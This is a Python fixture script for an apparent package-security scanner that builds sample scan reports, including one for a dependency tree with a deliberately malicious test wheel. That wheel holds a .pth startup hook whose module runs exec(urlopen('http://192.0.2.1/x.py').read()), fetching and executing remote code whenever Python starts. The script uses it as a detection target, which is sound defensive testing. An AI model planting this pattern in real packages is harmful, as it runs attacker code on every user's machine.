"""Build the sample reports in ``samples/``.

``report-v1.sample.json`` is a Block report with every scan section populated.

The harmless ``bs-fixture-install-remote`` package is served from an in-memory registry (no
network), scanned with ``samples/policy.sample.toml`` so one finding is waived by an exception, and
reported at a fixed time. Durations are set to 0 so that only the archive's hashes and size can
differ, and only between zlib builds; a test fails when the report code changes and the sample was
not rebuilt.

``report-v1.tree.sample.json`` is about a harmless Python package that would bring along one which
runs a download whenever Python starts, one that could not be downloaded, and one that is fine.

Usage, from the repository root::

    python -m tests.fixtures.report_sample
"""

from __future__ import annotations

import json
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

from boomstack.acquisition.fetch import FetchError
from boomstack.acquisition.integrity import compute_sri
from boomstack.asked import AskedPip
from boomstack.config import load_config
from boomstack.deadline import NO_DEADLINE
from boomstack.ecosystems.pypi.spec import parse_spec
from boomstack.installers.plan import InstallPlan, PlannedPackage
from boomstack.policy.engine import load_policy
from boomstack.report import build_report, dump_report
from boomstack.scan import run_scan, scan_planned
from boomstack.tree import PackageScan
from boomstack.tree_report import build_tree_report
from tests.conftest import REGISTRY, FakeFetcher, StaticAdvisories, packument, serve_pypi
from tests.fixtures.build_fixtures import build
from tests.fixtures.pip_environment import make_wheel
from tests.fixtures.python_packages import TARGET, file_url
from tests.fixtures.zip_builder import ZipMember, make_wheel_archive

SAMPLE_PATH = Path("samples/report-v1.sample.json")
TREE_SAMPLE_PATH = Path("samples/report-v1.tree.sample.json")
POLICY_PATH = Path("samples/policy.sample.toml")
NAME = "bs-fixture-install-remote"
NOW = datetime(2026, 12, 9, 12, 0, tzinfo=UTC)


def _iso(days_ago: int) -> str:
    return (NOW - timedelta(days=days_ago)).isoformat().replace("+00:00", "Z")


def _registry() -> FakeFetcher:
    data = build(NAME)
    doc = packument(NAME, {"1.0.0": data})
    doc["time"] = {"created": _iso(400), "modified": _iso(400), "1.0.0": _iso(400)}
    doc["maintainers"] = [{"name": "fixture-maintainer"}]
    doc["versions"]["1.0.0"]["_npmUser"] = {"name": "fixture-maintainer"}
    tarball = doc["versions"]["1.0.0"]["dist"]["tarball"]
    return FakeFetcher({f"{REGISTRY}/{NAME}": json.dumps(doc).encode(), tarball: data})


def _zero_durations(value: Any) -> Any:
    if isinstance(value, dict):
        return {k: 0 if k == "duration_ms" else _zero_durations(v) for k, v in value.items()}
    if isinstance(value, list):
        return [_zero_durations(v) for v in value]
    return value


def sample_report() -> dict[str, Any]:
    config = load_config()
    policy = load_policy(POLICY_PATH)
    run = run_scan(
        f"{NAME}@1.0.0",
        config,
        policy,
        "developer",
        fetcher=_registry(),
        advisories=StaticAdvisories(),  # no OSV request: the sample must not depend on the network
        now=NOW,
    )
    return _zero_durations(build_report(run, config, policy))


def _wheel_with_startup_code(name: str) -> bytes:
    folder = f"{name}-1.0.dist-info"
    return make_wheel_archive(
        folder,
        [
            ZipMember(f"{name}.pth", f"import {name}_start\n".encode()),
            ZipMember(
                f"{name}_start.py",
                b"from urllib.request import urlopen\n"
                b"exec(urlopen('http://192.0.2.1/x.py').read())\n",
            ),
            ZipMember(f"{folder}/METADATA", f"Name: {name}\nVersion: 1.0\n".encode()),
            ZipMember(f"{folder}/WHEEL", b"Wheel-Version: 1.0\n"),
        ],
    )


def tree_sample_report() -> dict[str, Any]:
    config = load_config()
    policy = load_policy()
    wheels = {
        name: make_wheel(name, "1.0") for name in ("sample_app", "sample_fine", "sample_gone")
    }
    wheels["sample_start"] = _wheel_with_startup_code("sample_start")
    fetcher = FakeFetcher()
    packages = []
    for module, data in sorted(wheels.items()):
        name, file = module.replace("_", "-"), f"{module}-1.0-py3-none-any.whl"
        fetcher.responses |= serve_pypi(name, {file: data}).responses
        integrity = compute_sri(data, "sha256")
        requested = name == "sample-app"
        packages.append(PlannedPackage(name, "1.0", file, file_url(file), integrity, requested))
        if name == "sample-gone":
            fetcher.responses[file_url(file)] = FetchError("the server answered with status 503")
    plan = InstallPlan(tuple(packages), ("sample-old",), "pip 26.3")
    asked = AskedPip(parse_spec("sample-app"), TARGET)
    scans = []
    for package in plan.packages:
        run = scan_planned(
            package,
            plan.installer,
            asked,
            config,
            policy,
            "developer",
            fetcher=fetcher,
            advisories=StaticAdvisories(),
            deadline=NO_DEADLINE,
            now=NOW,
        )
        scans.append(PackageScan(package, build_report(run, config, policy)))
    report = build_tree_report(
        asked, plan, scans, config, policy, "developer", duration_ms=0, now=NOW
    )
    return _zero_durations(report)


def main() -> None:
    for path, report in ((SAMPLE_PATH, sample_report()), (TREE_SAMPLE_PATH, tree_sample_report())):
        path.write_bytes(dump_report(report).encode("utf-8"))  # LF on every OS
        print(f"wrote {path}")


if __name__ == "__main__":
    main()
